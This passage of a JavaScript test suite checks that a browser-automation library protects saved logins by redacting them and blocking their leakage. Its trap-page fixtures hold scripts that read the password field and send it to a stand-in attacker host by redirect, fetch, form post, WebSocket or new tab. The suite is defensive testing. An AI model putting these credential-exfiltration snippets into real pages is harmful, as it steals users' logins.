// SPDX-License-Identifier: Apache-2.0
// The checks agreed for 0.1.0 after the second outside review, in its order and with its numbers. "control" marks what worked before too.
// Every variant is noted on its own, so one failure does not hide the next. Invented logins, made-up sites.
import test, { before, after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import { spawn } from 'node:child_process';
import { once } from 'node:events';
import { stage } from '../examples/run.mjs';
import { Approver, Credentials, Receipts, Redactor, Session, replay, save, totp } from '../src/index.mjs';
import { STORED, saved } from './stored.mjs';
import { TRAP, traps } from './trap-site.mjs';
let g, t;
before(async () => {
  [g, t] = await Promise.all([stage(), traps()]);
});
after(async () => {
  t?.close();
  await g?.stop();
});
const ODD = '12--34', // the spelling that got through
  tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'hands-ac-')),
  pause = (ms) => new Promise((r) => setTimeout(r, ms)),
  refs = (v) => Object.fromEntries(['username', 'password', 'totp_seed'].filter((k) => v[k]).map((k) => [k, 'pass=web/' + k])),
  go = (p, o = t.url) => ({ do: 'goto', value: o + p }),
  fill = (name, field, x = {}) => ({ do: 'fill', name, credential: 'mine', field, ...x }),
  user = fill('Username', 'username'),
  pass = fill('Password', 'password'),
  sign = { do: 'click', name: 'Sign in' },
  enter = { do: 'press', name: 'Password', value: 'Enter' },
  signIn = (q) => /sign in to http.* with your saved login/.test(q),
  FIELDS = `<label>Username <input name=u id=u autocomplete=username></label><label>Password <input name=p id=p type=password></label><label>Code <input name=c id=c autocomplete=one-time-code></label>`,
  FORM = (script = '', button = '<button id=b>Sign in</button>') =>
    `<form id=f method=post action=/in>${FIELDS}${button}</form><script>${script}</script>`;
const has = (l, v) =>
    l.some((x) => {
      const plain = x.all.replace(/\+/g, ' ');
      let open = plain;
      try {
        open = decodeURIComponent(plain);
      } catch {}
      return [x.all, plain, open].some((s) => s.includes(v));
    }),
  at = (o) => t.seen.filter((x) => x.at === new URL(o).host || (x.method === 'WS' && o === t.evil)),
  sent = () => t.seen.filter((x) => x.method === 'POST' && ['/in', '/elsewhere'].includes(x.path));
async function open({ values = TRAP, ask = () => true, add = {} } = {}) {
  const home = tmp(),
    n = { reads: 0 },
    read = async (x, { kind }) => (n.reads++, values[kind]),
    store = await saved(home, { name: 'mine', origin: t.url, values, sources: refs(values), read, ...add }),
    asked = [];
  const s = new Session({
    cdp: g.cdp,
    credentials: store,
    receipts: new Receipts(home, 'accept'),
    approver: new Approver(async (q) => (asked.push(q), ask(q, asked.filter(signIn).length))),
  });
  t.log.length = t.seen.length = 0;
  await s.connect();
  return { s, store, home, asked, n, signs: () => asked.filter(signIn).length };
}
/** f(session, x, ok): ok(what holds, its name) notes a failure and goes on. */
const T = (name, f, o) =>
  test(name, { timeout: 120000 }, async () => {
    const bad = [],
      ok = (c, what) => c || bad.push(what);
    await f(ok, async (g2, o2 = o) => {
      const x = await open(o2);
      try {
        await g2(x.s, x);
      } finally {
        await x.s.close();
      }
    });
    assert.deepEqual(bad, []);
  });
const box = (s, l = 'Password') => s.page.getByLabel(l).first().inputValue(),
  show = (s, html) => s.page.evaluate((h) => document.querySelector('main').insertAdjacentHTML('beforeend', h), html);

// ----- C1 -----
T('C1.1 exact forms', (ok, run) =>
  run(async (s) => {
    await s.act({ steps: [go('/plain')] });
    for (const [v, shown] of [
      [ODD, ODD],
      ['short', 'c2hvcnQ='],
    ]) {
      const r = new Redactor();
      r.add(v, { known: true });
      ok(!r.text(`is ${shown} so`).includes(shown), `${shown} in Redactor.text`);
      s.redact = new Redactor();
      s.secret(v, { known: true });
      await show(s, `<p>is ${shown} so</p>`);
      ok(!(await s.pageText()).includes(shown), `${shown} in Session.pageText`);
    }
  }),
);
T('C1.2 saved answers', (ok, run) =>
  run(async (s, { home }) => {
    t.page('/told', `<p>Your password is ${ODD}</p>`);
    await s.act({ steps: [go('/told')] });
    s.secret(ODD, { known: true });
    for (const [task, rule] of [
      ['capture', { find: 'password is (.{5})' }],
      ['within', { find: '(password.*)', within: 'password is .{5}' }],
      ['count', { find: '12--3', count: true }],
    ]) {
      const a = { task, steps: [1], answer: [{ label: 'x', ...rule }] },
        o = await save(s, home, a).catch((e) => 'error ' + e.message);
      ok(!o.includes('12-'), `save, ${task}: ${o}`);
      if (rule.count) ok(/x: 0/.test(o), `save, count: ${o}`);
      // Replay reads a task of its own, which is written here by hand, so it does not depend on what save did.
      const file = path.join(home, 'tasks', `by-hand-${task}.json`);
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(
        file,
        JSON.stringify({ v: 1, task: `by-hand-${task}`, inputs: {}, steps: [{ ...s.log[0], main: undefined }], answer: a.answer }),
      );
      const r = await replay(s, home, `by-hand-${task}`).catch((e) => ({ error: e.message }));
      ok(r.answer || !r.ok, `replay, ${task}: ran`);
      ok(!JSON.stringify(r.answer ?? r).includes('12-'), `replay, ${task}: ${JSON.stringify(r)}`);
      if (rule.count) ok(r.answer?.x === '0', `replay, count: ${JSON.stringify(r)}`);
    }
  }),
);
for (const [what, v, name] of [
  ['the odd one', ODD, 'C1.3 read and clip'],
  ['an ordinary one', 'fake-Passw0rd', 'C1.3 control: read and clip with an ordinary password'],
])
  T(name, (ok, run) =>
    run(async (s) => {
      const five = v.slice(0, 5);
      for (const [where, html] of [
        ['top', `<p>password is ${v}</p>`],
        ['frame', `<iframe title=inner srcdoc="<p>password is ${v}</p>"></iframe>`],
      ]) {
        t.page('/shown', html);
        await s.act({ steps: [go('/shown')] });
        s.secret(v, { known: true });
        ok(/\(0 of/.test(await s.observe({ query: five })), `${where}: query`);
        ok(/\(0 of/.test(await s.observe({ query: five, text: true })), `${where}: query of the text`);
        ok(/^ok: #\d+ wait/.test(await s.act({ steps: [{ do: 'wait', value: five, gone: true }] })), `${where}: gone`);
      }
      t.page('/cut', `<p>${'x'.repeat(394)} ${v}</p><button type=button>${'y'.repeat(114)} ${v}</button>`);
      await s.act({ steps: [go('/cut')] });
      for (const a of [{}, { full: true }, { text: true }, { query: 'xxx|yyy' }]) {
        const o = await s.observe(a);
        ok(/xxx|yyy/.test(o) && !o.includes(five), `cut text: ${JSON.stringify(a)}`);
      }
      s.page.evaluate((v) => alert('z'.repeat(194) + ' ' + v), v).catch(() => {});
      await pause(300);
      const o = await s.observe();
      ok(o.includes('zzz') && !o.includes(five), 'cut dialog');
    }),
  );
T('C1.4 uncertain name lookup', (ok, run) =>
  run(async (s) => {
    s.secret(ODD, { known: true });
    const count = '<script>window.n=0;addEventListener("click",()=>n++,true)</script>';
    t.page(
      '/many',
      Array.from({ length: 50 }, (_, i) => `<button type=button>Copy 12--3x ${i}</button>`).join('') +
        `<button type=button>Copy ${ODD}</button>${count}`,
    );
    await s.act({ steps: [go('/many')] });
    const l = s.page.getByRole('button', { name: 'Copy 12--3' });
    ok((await l.count()) === 51, 'the fixture');
    ok(await s.hides(l), 'the 51st match is looked at');
    let o = await s.act({ steps: [{ do: 'click', name: 'Copy 12--3' }] });
    ok(/step 1 /.test(o) && !/\b51\b/.test(o), `refused: ${o}`);
    ok((await s.page.evaluate(() => window.n)) === 0, 'nothing clicked');
    // The same guess, where the one match cannot be read.
    t.page('/one', `<button type=button>Copy ${ODD}</button>${count}`);
    await s.act({ steps: [go('/one')] });
    const proto = Object.getPrototypeOf(l),
      real = proto.ariaSnapshot;
    proto.ariaSnapshot = function (...a) {
      return String(this).includes('nth(') || String(this).includes('first()')
        ? Promise.reject(new Error('invented'))
        : real.apply(this, a);
    };
    try {
      o = await s.act({ steps: [{ do: 'click', name: 'Copy 12--3' }] });
    } finally {
      proto.ariaSnapshot = real;
    }
    ok(/no element named/.test(o), `refused when it cannot be read: ${o}`);
    ok((await s.page.evaluate(() => window.n)) === 0, 'nothing clicked when it cannot be read');
  }),
);
T('C1.5 task structure', (ok, run) =>
  run(async (s, { home }) => {
    t.page('/hello', '<p>Signed in as steps.</p>');
    await s.act({ steps: [go('/hello')] });
    s.secret('steps', { known: true, word: true });
    await save(s, home, { task: 'nav', steps: [1], answer: [{ label: 'who', find: 'Signed in as (\\S+)' }] });
    const raw = JSON.parse(fs.readFileSync(path.join(home, 'tasks', 'nav.json'), 'utf8'));
    ok(Array.isArray(raw.steps), `the key: ${Object.keys(raw)}`);
    const r = await replay(s, home, 'nav').catch((e) => ({ ok: false, error: e.message }));
    ok(r.ok, `replay: ${JSON.stringify(r)}`);
    ok(!/\bsteps\b/.test(await s.pageText()) && !/\bsteps\b/.test(JSON.stringify(r.answer ?? '')), 'the username stays masked');
  }),
);

// ----- C2 -----
const code = () => [-1, 0, 1].map((i) => totp(TRAP.totp_seed, Date.now() + i * 30000)),
  value = { username: () => [TRAP.username], password: () => [ODD], code };
async function outbound(ok, run, field, ways) {
  for (const [way, js] of Object.entries(ways)) {
    const id = { username: 'u', password: 'p', code: 'c' }[field];
    t.page('/out', `${FIELDS}<button type=button onclick="${js.replaceAll('VALUE', `${id}.value`)}">Go on</button>`);
    await run(
      async (s) => {
        const label = { username: 'Username', password: 'Password', code: 'Code' }[field],
          o = await s.act({ steps: [go('/out'), fill(label, field), { do: 'click', name: 'Go on' }] });
        await pause(500);
        ok(/#2 fill/.test(o), `${field}, ${way}: typed: ${o}`);
        const all = o + (await s.observe());
        ok(
          /It was blocked: it carries your saved|blocked: it carries your saved/.test(all),
          `${field}, ${way}: refused for what it carries: ${all}`,
        );
        ok(!value[field]().some((v) => has(at(t.evil), v)), `${field}, ${way}: nothing arrived`);
      },
      { values: { ...TRAP, password: ODD } },
    );
  }
}
const WAYS = () => ({
  document: `location='${t.evil}/pic?x='+encodeURIComponent(VALUE)`,
  script: `fetch('${t.evil}/in',{method:'POST',mode:'no-cors',body:JSON.stringify({x:VALUE})})`,
});
T('C2.1 ordinary outbound values: password', (ok, run) => outbound(ok, run, 'password', WAYS()));
T('C2.1 ordinary outbound values: username alone', (ok, run) => outbound(ok, run, 'username', WAYS()));
T('C2.1 control: a one-time code', (ok, run) => outbound(ok, run, 'code', WAYS()));
T('C2.2 recipient scope', async (ok, run) => {
  // Signed in at B first, then at A with the same password. A script of A then sends to B.
  await run(
    async (s, { store, asked }) => {
      await store.add({ name: 'second', origin: t.other, sources: refs(TRAP) });
      t.page(
        '/a-to-b',
        `${FIELDS}<button type=button onclick="fetch('${t.other}/in',{method:'POST',mode:'no-cors',body:'from-a='+p.value})">Go on</button>`,
      );
      const o = await s.act({
        steps: [go('/plain', t.other), { ...pass, credential: 'second' }, sign, go('/a-to-b'), pass, { do: 'click', name: 'Go on' }],
      });
      await pause(400);
      ok(at(t.other).some((x) => x.path === '/in') && /#5 fill/.test(o), `both sign-ins went well: ${o}`);
      ok(!at(t.other).some((x) => x.all.includes('from-a=')), 'nothing goes from A to B');
      ok(asked.filter(signIn).length === 2, 'two sign-ins, two questions');
    },
    { ask: (q) => !/send your saved/.test(q) },
  );
  for (const yes of [true, false])
    await run(
      async (s, { asked }) => {
        const o = await s.act({ steps: [go('/same-site'), pass, sign] }),
          q = asked.filter((x) => /send your saved/.test(x));
        ok(q.length === 1 && q[0].includes(t.other), `the one recipient is named: ${o}`);
        ok(has(at(t.other), TRAP.password) === yes, `sent after ${yes ? 'yes' : 'no'}: ${has(at(t.other), TRAP.password)}`);
        ok(!has(at(t.evil), TRAP.password), 'nobody else');
      },
      { ask: (q) => yes || !/send your saved/.test(q) },
    );
  // The answer ends with its sign-in: a second one asks again, also for the password of the first.
  for (const [how, f] of [
    ['a second sign-in', (s) => s.act({ steps: [user] })],
    [
      'a refused form',
      async (s) => {
        await s.page.evaluate(
          ([o]) =>
            document
              .querySelector('main')
              .insertAdjacentHTML(
                'beforeend',
                `<iframe name=w></iframe><form id=g target=w method=post action="${o}/in"><input type=hidden name=x value="${p.value}"></form>`,
              ),
          [t.evil],
        );
        await s.page.evaluate(() => g.submit());
        await pause(300);
        ok(!at(t.evil).length && /blocked: it carries your saved password/.test(await s.observe()), 'the form itself is blocked');
      },
    ],
  ])
    await run(async (s, { asked }) => {
      await s.act({ steps: [go('/same-site'), user, pass, sign] });
      const count = () => asked.filter((q) => /send your saved password/.test(q)).length,
        arrived = () => at(t.other).filter((x) => x.method === 'POST').length;
      ok(count() === 1 && arrived() === 1, `${how}: the first time`);
      await f(s);
      await s.page.evaluate((o) => void fetch(o + '/in', { method: 'POST', mode: 'no-cors', body: 'p=' + p.value }), t.other);
      await pause(500);
      ok(count() === 2, `${how}: ${count()} questions for the recipient`);
    });
  // An answer counts only while its sign-in does: not once that has run out or ended, also if that happens while the question is open.
  for (const [how, first, then] of [
    ['it has run out', () => {}, (s) => (s.signin.until = Date.now() - 1)],
    ['it has ended', () => {}, (s) => (s.signin = null)],
    ['it runs out while the question is open', (s) => (s.signin.until = Date.now() - 1), null],
    ['it ends while the question is open', (s) => (s.signin = null), null],
  ]) {
    let s0,
      n = 0;
    await run(
      async (s) => {
        s0 = s;
        const send = () =>
            s.page.evaluate((o) => void fetch(o + '/in', { method: 'POST', mode: 'no-cors', body: 'p=' + p.value }), t.other),
          arrived = () => at(t.other).filter((x) => has([x], TRAP.password)).length;
        ok(/#3 fill/.test(await s.act({ steps: [go('/same-site'), user, pass] })), `${how}: typed`);
        await send();
        await pause(400);
        ok(n === 1 && arrived() === (then ? 1 : 0), `${how}: after the first question ${arrived()} arrived`);
        if (!then) return;
        then(s);
        await send();
        await pause(400);
        ok(n === 2, `${how}: ${n} questions`);
        ok(arrived() === 1, `${how}: ${arrived()} arrived, though the second answer was no`);
      },
      {
        ask: (q) => {
          if (!/send your saved/.test(q)) return true;
          if (++n === 1) first(s0);
          return n === 1;
        },
      },
    );
  }
  t.page('/form-other', FORM(`f.action='${t.other}/in'`));
  await run(async (s, { asked }) => {
    const o = await s.act({ steps: [go('/form-other'), pass, sign] });
    ok(/stopped/.test(o) && !asked.some((q) => /send your saved/.test(q)), `a form gets no such question: ${o}`);
    ok(!at(t.other).length, 'a form does not get there');
  });
  // co.uk needs real names, so the request is put to the session itself.
  for (const [a, b] of [['https://shop.co.uk', 'https://collect.co.uk']]) {
    const asked = [],
      s = new Session({ cdp: '', receipts: new Receipts(tmp(), 'x'), approver: new Approver(async (q) => (asked.push(q), true)) }),
      redact = new Redactor();
    redact.add(TRAP.password, { known: true });
    s.page = { url: () => a + '/' };
    s.bye = new Promise(() => {});
    s.kept.push({ origin: a, what: 'password', redact, same: 'x', asked: {}, until: Infinity, fields: new Set() });
    const blocked = await s.leaks({
      method: 'POST',
      url: b + '/in',
      body: `p=${TRAP.password}`,
      headers: {},
      script: true,
      document: false,
    });
    ok(blocked && !asked.length, 'two names under co.uk are two sites');
  }
});
const watch = 'window.n=0;p.addEventListener("input",()=>n++);';
T('C2.3 final write', async (ok, run) => {
  t.page('/watched', FORM(watch));
  for (const [what, js] of [
    ['action', "f.action='/elsewhere'"],
    ['only the query of the action', "f.action='/in?m=2'"],
    ['submit override', "b.setAttribute('formaction','/elsewhere')"],
  ])
    await run(async (s) => {
      await s.act({ steps: [go('/watched')] });
      const real = s.page.__hatch.send;
      let reached = 0;
      s.page.__hatch.send = async function (m, p) {
        // The very call that writes, in this version and the one before.
        const writes =
          m === 'Runtime.callFunctionOn' && /insertText/.test(p.functionDeclaration) && p.arguments?.some((a) => a.value === TRAP.password);
        if (writes && !reached++) await s.page.evaluate(js);
        return real.call(this, m, p);
      };
      const o = await s.act({ steps: [pass] });
      ok(reached === 1, `${what}: the write was reached`);
      ok(/step 1 .*changed its form/.test(o), `${what}: refused: ${o}`);
      ok((await s.page.evaluate(() => window.n)) === 0 && (await box(s)) === '', `${what}: nothing written`);
    });
  for (const [what, js] of [
    ['action', "f.action='/elsewhere'"],
    ['only the query of the action', "f.action='/in?m=2'"],
    ['submit override', "b.setAttribute('formaction','/elsewhere')"],
  ]) {
    t.page('/on-focus', FORM(`${watch}p.addEventListener('focus',()=>{${js}})`));
    await run(async (s) => {
      const o = await s.act({ steps: [go('/on-focus'), pass] });
      ok(/step 2 .*changed its form/.test(o), `${what} on focus: refused: ${o}`);
      ok((await s.page.evaluate(() => window.n)) === 0 && (await box(s)) === '', `${what} on focus: nothing written`);
    });
  }
});
T('C2.3 control: focus that jumps away', (ok, run) =>
  run(async (s) => {
    const o = await s.act({ steps: [go('/focus'), pass] });
    ok(/#2 fill/.test(o) && (await box(s)) === TRAP.password, `written where it belongs: ${o}`);
    ok((await box(s, 'Public note')) === '', 'the other field is empty');
  }),
);
for (const [what, js] of [
  ['the form is replaced by an equal one', 'f.replaceWith(f.cloneNode(true))'],
  ['the form changes its action', "f.action='/elsewhere'"],
  ['only the query of the action changes', "f.action='/in?new=1'"],
  ['the button is replaced', 'b.replaceWith(b.cloneNode(true))'],
])
  T(`C2.4 actual submission: ${what}`, async (ok, run) => {
    // Once, just after Hands has typed and before it does anything else.
    t.page('/then', FORM(`window.done=0;p.addEventListener('input',()=>queueMicrotask(()=>{if(!done++){${js}}}))`));
    for (const [how, steps] of [
      ['fill with Enter', [{ ...pass, submit: true }]],
      ['Enter', [pass, enter]],
      ['button', [pass, sign]],
    ])
      await run(
        async (s) => {
          const o = await s.act({ steps: [go('/then'), ...steps] });
          const done = await s.page.evaluate(() => window.done).catch(() => undefined);
          ok(done !== 0, `${how}: typed, then changed`);
          ok(done !== undefined, `${how}: the page was submitted`);
          ok(/step \d .*stopped: the page changed its form/.test(o), `${how}: refused for the changed form: ${o}`);
          await pause(200);
          ok(!sent().length, `${how}: ${sent().length} sent`);
        },
        // Yes to every question: only the changed form can stand in the way, and without that check the login is really sent.
        { ask: () => true },
      );
  });
T('C2.4 actual submission: neither the field nor the button has a form', async (ok, run) => {
  t.page(
    '/no-forms',
    `<div>${FIELDS}</div><footer><button type=button onclick="window.n=1;fetch('/in',{method:'POST',body:'p='+p.value})">Sign in</button></footer>`,
  );
  for (const yes of [false, true])
    await run(
      async (s, { asked }) => {
        const o = await s.act({ steps: [go('/no-forms'), pass, sign] });
        await pause(200);
        ok(/#2 fill/.test(o) && asked.filter((q) => /press "Sign in"/.test(q)).length === 1, `it has a question of its own: ${asked}`);
        ok(
          (await s.page.evaluate(() => window.n)) === (yes ? 1 : undefined) && sent().length === (yes ? 1 : 0),
          `clicked and sent only after a yes (${yes})`,
        );
      },
      { ask: (q) => signIn(q) || (yes && /press "Sign in"/.test(q)) },
    );
});
T('C2.4 actual submission: a button with no form, and an Enter that fails', async (ok, run) => {
  t.page('/apart', `${FORM('', '')}<button type=button onclick="fetch('/in',{method:'POST',body:'p='+p.value})">Sign in</button>`);
  await run(
    async (s, { asked }) => {
      const o = await s.act({ steps: [go('/apart'), pass, sign] });
      ok(/#2 fill/.test(o) && /step 3 /.test(o), `the button is refused: ${o}`);
      ok(asked.length === 1 && !sent().length, `nothing was sent: ${asked}`);
    },
    { ask: signIn },
  );
  await run(async (s) => {
    await s.act({ steps: [go('/plain')] });
    const proto = Object.getPrototypeOf(await s.page.$('body')),
      real = proto.press;
    let tried = 0;
    proto.press = async () => {
      tried++;
      throw new Error('invented');
    };
    try {
      const o = await s.act({ steps: [{ ...pass, submit: true }] });
      ok(tried === 1 && /ok: none/.test(o) && /step 1 /.test(o), `an Enter that failed is not a success: ${o}`);
      ok(!sent().length, 'nothing was sent');
    } finally {
      proto.press = real;
    }
  });
});
T('C2.5 lost inspection', async (ok, run) => {
  const WS = `const ws=new WebSocket('${t.evil.replace('http', 'ws')}/ws')`,
    breaks = (s, what) => {
      const real = s.workers.send.bind(s.workers);
      let n = 0;
      s.workers.send = (m, p, sid) => (sid && m === what ? (n++, Promise.reject(new Error('invented'))) : real(m, p, sid));
      return () => n;
    };
  // A new tab that cannot be watched.
  t.page('/opens', `${FIELDS}<button type=button onclick="window.open('/popped')">Go on</button>`);
  await run(async (s) => {
    await s.act({ steps: [go('/opens'), pass] });
    const n = breaks(s, 'Fetch.enable');
    await s.act({ steps: [{ do: 'click', name: 'Go on' }] });
    await pause(700);
    ok(n() > 0, 'tab: the failure happened');
    ok(!t.seen.some((x) => x.path === '/popped'), 'tab: it never started');
  });
  // A frame of another site inside the page.
  t.page('/framed', `${FORM()}<iframe title=inner src="${t.evil}/popped"></iframe>`);
  await run(async (s) => {
    const n = breaks(s, 'Fetch.enable');
    const o = await s.act({ steps: [go('/framed'), { do: 'wait', value: 'Sign in' }, pass] });
    ok(n() > 0, 'frame: the failure happened');
    ok(/step 3 .*stopped: .*could not be watched/.test(o), `frame: refused: ${o}`);
    ok((await box(s)) === '', 'frame: nothing typed');
  });
  // Sockets that are already open.
  t.page('/ws-long', `${FIELDS}<button type=button onclick="ws.send('x'.repeat(20001)+p.value)">Go on</button><script>${WS}</script>`);
  await run(async (s) => {
    const o = await s.act({ steps: [go('/ws-long'), pass, { do: 'click', name: 'Go on' }] });
    await pause(400);
    ok(
      /#2 fill/.test(o) && /blocked: it carries your saved/.test(o + (await s.observe())),
      'long message: looked at to its end, and blocked',
    );
    ok(!has(at(t.evil), TRAP.password), 'long message: nothing arrived');
  });
  t.page('/ws-late', `${FIELDS}<script>${WS}</script>`);
  await run(async (s) => {
    const o = await s.act({ steps: [go('/ws-late'), pass] });
    await s.page.evaluate(() => {
      const real = Date.now;
      Date.now = () => real() + 301000;
      ws.send('p=' + p.value);
    });
    await pause(500);
    ok(/#2 fill/.test(o) && /blocked: it carries your saved/.test(await s.observe()), 'after five minutes: looked at, and blocked');
    ok(!has(at(t.evil), TRAP.password), 'after five minutes: nothing arrived');
  });
});
T('C2.5 a new tab sends nothing before its guard is in place, or without it', async (ok, run) => {
  t.page('/popped', "<p>New tab</p><img src='/popped-pic?x=1'><script>fetch('/popped-script?x=1')</script>");
  t.page('/opens', `${FIELDS}<button type=button onclick="window.tab=window.open('/popped')">Go on</button>`);
  // An empty tab makes no request for itself. A frame that is put into it does.
  t.page(
    '/fills',
    `${FIELDS}<button type=button onclick="tab=window.open('');const f=tab.document.createElement('iframe');f.src='${t.url}/popped';tab.document.body.append(f)">Go on</button>`,
  );
  const out = () => t.seen.filter((x) => x.path.startsWith('/popped')).map((x) => x.path);
  for (const p of ['/opens', '/fills'])
    for (const fails of [true, false])
      await run(async (s) => {
        const what = `${p}, the guard ${fails ? 'fails' : 'is slow'}`;
        await s.act({ steps: [go(p), pass] });
        const first = s.page,
          real = s.workers.send.bind(s.workers);
        let set = 0,
          early;
        const t0 = Date.now(),
          until = async (f) => {
            while (!f() && Date.now() - t0 < 15000) await pause(50);
          };
        s.workers.send = async (m, a, sid) => {
          if (sid && m === 'Fetch.enable') {
            set++;
            await pause(1200);
            early ??= out();
            if (fails) throw new Error('invented');
          }
          if (m === 'Target.closeTarget') await pause(800); // Chrome under load
          return real(m, a, sid);
        };
        s.act({ steps: [{ do: 'click', name: 'Go on' }] }).catch(() => {});
        await until(() => early);
        const took = Date.now() - t0;
        if (!fails) await until(() => ['/popped', '/popped-pic', '/popped-script'].every((x) => out().includes(x)));
        await pause(2000); // what is not to come gets the time to
        ok(set === 1 && (await first.evaluate(() => !!window.tab)), `${what}: a tab was opened, ${set} guard`);
        ok(!first.isClosed(), `${what}: the first tab is still there`);
        ok(early?.length === 0, `${what}: before the guard (${took} ms): ${early}`);
        if (fails) ok(!out().length, `${what}: without the guard: ${out()}`);
        else
          ok(
            ['/popped', '/popped-pic', '/popped-script'].every((x) => out().includes(x)),
            `${what}: and then it works: ${out()}`,
          );
        s.workers.send = real;
        // Other tabs go on as before.
        t.seen.length = 0;
        await first.evaluate(() => fetch('/still?x=1'));
        ok(
          t.seen.some((x) => x.path === '/still'),
          `${what}: the first tab still works`,
        );
      });
});
T('C2.5 what an empty new tab loads waits for its guard, and the first tab goes on', async (ok, run) => {
  // Chrome gives these the name of the tab that opened the empty one.
  // A tab whose guard failed is emptied before it is closed, and is out of reach from then on.
  const page = (blank) => `${FIELDS}<button type=button id=go>Go on</button><script>
    const pre=(d,n)=>d.head.append(Object.assign(d.createElement('link'),{rel:'prefetch',href:'${t.url}/tab-'+n}));
    go.onclick=()=>{ const w=window.tab=window.open(''); ${blank}
      const load=(n)=>{try{pre(w.document,'pre'+n);w.fetch('${t.url}/tab-fetch'+n).catch(()=>{});new w.Image().src='${t.url}/tab-image'+n;(window.ran??=[]).push(n)}
        catch(e){if(n===1||e.name!=='SecurityError')(window.odd??=[]).push(n+' '+e.name+': '+e.message);else window.lost=n}
        fetch('/first-fetch'+n).catch(()=>{});new Image().src='/first-image'+n;
        document.head.append(Object.assign(document.createElement('link'),{rel:'prefetch',href:'/first-pre'+n}))};
      load(1); window.second=()=>load(2) }</script>`;
  t.page('/empty', page(''));
  t.page('/written', page("w.document.write('<head></head><p>Written');w.document.close();"));
  const out = (x) => t.seen.map((q) => q.path.slice(1)).filter((q) => q.startsWith(x)),
    three = (x, n) => ['pre', 'fetch', 'image'].map((k) => `${x}-${k}${n}`);
  for (const p of ['/empty', '/written'])
    for (const fails of [true, false])
      await run(async (s) => {
        const what = `${p}, the guard ${fails ? 'fails' : 'is slow'}`;
        await s.act({ steps: [go(p), pass] });
        const first = s.page,
          real = s.workers.send.bind(s.workers);
        const came = async (ms, n) => {
          const t0 = Date.now(); // the first tab's own requests must arrive meanwhile, however slow the computer is
          while (Date.now() - t0 < ms || (!three('first', n).every((x) => out('first').includes(x)) && Date.now() - t0 < 8000))
            await pause(50);
          return [out('tab'), out('first')];
        };
        let before, closing;
        s.workers.send = async (m, a, sid) => {
          if (sid && m === 'Fetch.enable' && !before) {
            before = await came(350, 1);
            if (fails) throw new Error('invented');
          }
          if (m === 'Target.closeTarget') {
            await first.evaluate(() => second());
            closing = await came(700, 2);
          }
          return real(m, a, sid);
        };
        s.act({ steps: [{ do: 'click', name: 'Go on' }] }).catch(() => {});
        for (const end = Date.now() + 30000; !(fails ? closing : before) && Date.now() < end;) await pause(50);
        if (!fails) await first.evaluate(() => second());
        await pause(1500);
        ok(before?.[0].length === 0, `${what}: before the guard: ${before?.[0]}`);
        ok(
          three('first', 1).every((x) => before?.[1].includes(x)),
          `${what}: the first tab, before the guard: ${before?.[1]}`,
        );
        if (fails) {
          ok(!out('tab').length, `${what}: without the guard: ${out('tab')}`);
          ok(
            [...three('first', 1), ...three('first', 2)].every((x) => closing?.[1].includes(x)),
            `${what}: the first tab, before the other closed: ${closing?.[1]}`,
          );
        } else
          ok(
            [...three('tab', 1), ...three('tab', 2)].every((x) => out('tab').includes(x)),
            `${what}: and then all of it: ${out('tab')}`,
          );
        const [ran, odd, lost] = await first.evaluate(() => [window.ran, window.odd, window.lost]);
        ok(ran?.[0] === 1 && !odd, `${what}: the first time all of it ran in the new tab: ${ran}, ${odd}`);
        ok(fails ? ran.length === 1 && lost === 2 : ran.length === 2 && !lost, `${what}: the second time: ${ran}, lost ${lost}`);
        s.workers.send = real;
        t.seen.length = 0;
        await first.evaluate(() => fetch('/still?x=1'));
        ok(out('still').length === 1, `${what}: the first tab afterwards`);
      });
});
T(
  'C2.5 a new tab whose requests a service worker makes: nothing goes out once its guard has failed, also after it closed',
  async (ok, run) => {
    t.script(
      '/sw.js',
      "oninstall=()=>skipWaiting();onactivate=(e)=>e.waitUntil(clients.claim());onfetch=(e)=>{if(e.request.method==='GET')e.respondWith(fetch(e.request))}",
    );
    t.page('/sw-first', '<p>New tab');
    t.page(
      '/sw-opens',
      `${FIELDS}<button type=button onclick="window.tab=window.open('/sw-first');fetch('/sw-own')">Go on</button><script>navigator.serviceWorker.register('/sw.js')</script>`,
    );
    const out = (x) => t.seen.filter((q) => q.path === x).length;
    for (const fails of [true, false])
      await run(async (s) => {
        const what = `the guard ${fails ? 'fails' : 'is slow'}`;
        await s.act({ steps: [go('/sw-opens')] });
        await s.page.waitForFunction(() => navigator.serviceWorker.controller);
        await s.act({ steps: [pass] });
        const first = s.page,
          real = s.workers.send.bind(s.workers);
        let early, closed;
        s.workers.send = async (m, a, sid) => {
          if (sid && m === 'Fetch.enable' && early === undefined) {
            await pause(350);
            early = out('/sw-first');
            if (fails) throw new Error('invented');
          }
          if (m === 'Target.closeTarget') {
            await pause(700);
            closed = true;
          }
          return real(m, a, sid);
        };
        s.act({ steps: [{ do: 'click', name: 'Go on' }] }).catch(() => {});
        for (const end = Date.now() + 15000; !(fails ? closed : early !== undefined && out('/sw-first')) && Date.now() < end;)
          await pause(50);
        await pause(fails ? 5000 : 500); // longer than Hands waits to see whose request it is
        ok(early === 0, `${what}: before the guard: ${early}`);
        ok(out('/sw-first') === (fails ? 0 : 1), `${what}: afterwards: ${out('/sw-first')}`);
        ok(out('/sw-own') === 1, `${what}: the first tab's own request: ${out('/sw-own')}`);
        s.workers.send = real;
        await first.evaluate(async () => {
          await fetch('/still');
          for (const r of await navigator.serviceWorker.getRegistrations()) await r.unregister();
        });
        ok(out('/still') === 1, `${what}: the first tab afterwards`);
      });
  },
);
T('C2.5 a new tab with a login in its address, and a guard that is slow', async (ok, run) => {
  for (const [name, field, l] of [
    ['Password', 'password', 'p'],
    ['Username', 'username', 'u'],
  ]) {
    t.page(
      '/opens-out',
      `${FIELDS}<button type=button id=go>Go on</button><script>go.onclick=()=>{
      const v=document.querySelector('[name=${l}]').value;window.open('${t.evil}/pic?x='+encodeURIComponent(v))}</script>`,
    );
    for (const ms of [0, 350, 1200])
      await run(async (s) => {
        await s.act({ steps: [go('/opens-out'), fill(name, field)] });
        const real = s.workers.send.bind(s.workers);
        let slow = 0;
        s.workers.send = async (m, a, sid) => {
          if (sid && m === 'Fetch.enable' && !slow++) await pause(ms);
          return real(m, a, sid);
        };
        s.act({ steps: [{ do: 'click', name: 'Go on' }] }).catch(() => {});
        await pause(ms + 3000);
        ok(slow > 0, `${field}, ${ms} ms: a tab was opened`);
        ok(!at(t.evil).length, `${field}, ${ms} ms: ${at(t.evil).length} requests arrived`);
      });
